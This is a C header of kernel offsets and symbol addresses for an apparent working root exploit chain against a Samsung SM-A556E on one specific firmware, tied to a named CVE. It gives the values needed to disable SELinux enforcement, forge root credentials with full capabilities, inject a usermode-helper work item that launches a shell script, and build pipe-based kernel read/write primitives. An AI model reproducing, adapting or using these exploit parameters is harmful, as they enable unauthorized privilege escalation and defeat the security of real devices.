/*
 * offsets.h -- SM-A556E (a55x / S5E8845), firmware A556EXXUIEZJ1,
 * kernel 6.1.162-android14-11.
 *
 * Default values target the retail A556EXXUIEZJ1 device image (the tested
 * CVE-2026-98260 chain).  The OSS/Kleaf build produced from
 * reference/a556e_defconfig differs by +0x40 for a few data symbols;
 * define A556_OSS_KERNEL (make VARIANT=oss) to use that build.
 *
 * References:
 *   reference/a556e_defconfig          exact kernel .config
 *   reference/a556e-profile.h          OSS/Kleaf VA + struct profile
 *   reference/a556e-System.map.symbols symbol excerpt from that build
 *
 * Semua alamat = link-time VA (KIMAGE_VA_BASE + offset); slide ditambahkan runtime.
 */
#ifndef OFFSETS_H
#define OFFSETS_H

#define PAGE 4096UL

/* do_timer_create+0xa8: return address kmem_cache_alloc(posix_timers_cache).
 * Disasm EZJ1: bl kmem_cache_alloc @ ffffffc008194efc -> return ...4f00. */
#define STATIC_TIMER_SITE 0xffffffc008194f00ULL
#define TIMER_SITE_LOW21 0x194f00ULL
#define TIMER_ALLOC 0x108ULL

/* cred_jar: sizeof(struct cred)=176, HWCACHE_ALIGN alloc=192. */
#define CRED_REQ 0xb0ULL
#define CRED_ALLOC 0xc0ULL

/* Link-time symbol addresses (symtab device). */
#define SELINUX_STATE_STATIC 0xffffffc00a5c9318ULL
#define PANIC_ON_WARN_STATIC 0xffffffc00a2cac08ULL
/* Zero 8 byte di state-7 agar field "initialized" (+2) tidak ikut lenyap. */
#define SELINUX_ENFORCE_ZAP (SELINUX_STATE_STATIC - 7ULL)

/* workqueue UMH injection. dfl_pwq = bits_offset 1408/8 = 0xb0 (BTF). */
#define SYSTEM_UNBOUND_WQ_STATIC 0xffffffc00a2cac60ULL
#define UMH_EXEC_WORK_STATIC 0xffffffc0080d4554ULL
#define WQ_DFL_PWQ_OFF 0xb0ULL
#define PWQ_POOL_OFF 0x00ULL
#define PWQ_WQ_OFF 0x08ULL
#define PWQ_WORK_COLOR_OFF 0x10ULL
#define PWQ_REFCNT_OFF 0x18ULL
#define PWQ_NR_IN_FLIGHT_OFF 0x1cULL
#define PWQ_NR_ACTIVE_OFF 0x5cULL
#define PWQ_MAX_ACTIVE_OFF 0x60ULL
#define POOL_WORKLIST_OFF 0x28ULL
#define WORK_DATA_OFF 0x00ULL
#define WORK_ENTRY_OFF 0x08ULL
#define WORK_FUNC_OFF 0x18ULL

struct umh_completion
{
    unsigned done;
    unsigned pad0;
    unsigned lock;
    unsigned pad1;
    unsigned long long next;
    unsigned long long prev;
};
struct umh_kernel_data
{
    struct umh_completion completion; /* 32 */
    char path[256];
    char arg[16];
    char uid[16];
    unsigned long long argv[4];
    unsigned long long envp[1];
};
struct umh_subprocess_info
{
    unsigned char work[48];
    unsigned long long complete;
    unsigned long long path;
    unsigned long long argv;
    unsigned long long envp;
    int wait;
    int retval;
    unsigned long long init;
    unsigned long long cleanup;
    unsigned long long data;
};
#define ROOT_UMH_WORK_OFF 0x400
#define ROOT_UMH_DATA_OFF 0x800
#define ROOT_UMH_PWQ_OFF 0xa00

#define ROOT_UMH_PATH "/system/bin/sh"
#define ROOT_UMH_ARG "/data/local/tmp/samtimer/umh_action.sh"

/* DEFEX creds_fast_hash (BTF/symtab). */
#define CREDS_FAST_HASH_STATIC 0xffffffc00a64d868ULL

#define CRED_UID_OFF 0x4ULL
#define CRED_SECUREBITS_OFF 0x24ULL
#define SELINUX_BLOB_OFF 0x0ULL
#define SELINUX_SID_KERNEL 1U
#define FULLCAP 0x1ffffffffffULL

#define ROOT_USER_STATIC 0xffffffc00a2f0900ULL
#define INIT_USER_NS_STATIC 0xffffffc00a2f0670ULL
#define INIT_UCOUNTS_STATIC 0xffffffc00a2f20d8ULL
#define INIT_GROUPS_STATIC 0xffffffc00a2f1c20ULL

#define OFF_TASK_CRED 0x838ULL
/* dup_task_struct: bl kmem_cache_alloc_node @ ...acb48 -> return ...acb4c,
 * req=alloc=0x12c0 (4800). prepare_creds: return ...e5e40. */
#define TASK_ALLOC_LOW21 0xacb4cULL
#define TASK_ALLOC_BYTES 0x12c0ULL
#define CRED_SITE_STATIC 0xffffffc0080e5e40ULL
#define TASK_SITE_STATIC 0xffffffc0080acb4cULL

/*
 * task_struct.posix_cputimers @0x790 (BTF); bases[] 24B:
 *   base_i.tqhead.rb_root.rb_node  = 0x798 / 0x7b0 / 0x7c8
 *   rb_leftmost (yang direpair)     = 0x7a0 / 0x7b8 / 0x7d0
 */
#define OFF_TQ_LEFTMOST_0 0x7A0ULL
#define OFF_TQ_LEFTMOST_1 0x7B8ULL
#define OFF_TQ_LEFTMOST_2 0x7D0ULL

/* task_struct.loginuid @0x8F8 (BTF; proc_loginuid_read membaca [X0,#0x8F8]). */
#define OFF_TASK_LOGINUID 0x8F8ULL

/* pipe read/write primitive. pipe_inode_info.bufs @0xa8, pipe_buffer size 0x28.
 * Retail A556EXXUIEZJ1 device image : ...d190 (default, tested chain).
 * OSS/Kleaf build from our config  : ...d1d0 (A556_OSS_KERNEL). */
#ifdef A556_OSS_KERNEL
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00920d1d0ULL
#else
#define ANON_PIPE_BUF_OPS_STATIC 0xffffffc00920d190ULL
#endif
#define VMEMMAP_BASE 0xfffffffe00000000ULL
#define MEMSTART_ADDR 0x80000000ULL
#define STRUCT_PAGE_SIZE 0x40ULL
#define PIPE_INFO_BUF_OFF 0xa8ULL
#define PIPE_BUF_FAKE_OFF 0x28ULL

/* Kernel image phys load + kandidat (umh dry-run memvalidasi read-only). */
#define KERNEL_VA_BASE 0xffffffc008000000ULL
#define KERNEL_PHYS_LOAD 0x80000000ULL
#define KERNEL_PHYS_CANDIDATES \
    0x80000000ULL, 0xa8000000ULL, 0xa0000000ULL, 0x88000000ULL, \
    0x90000000ULL, 0xb0000000ULL, 0x800000000ULL

#define POOL_NR_WORKERS_OFF 0x38ULL
#define POOL_NR_IDLE_OFF 0x3cULL

#endif /* OFFSETS_H */
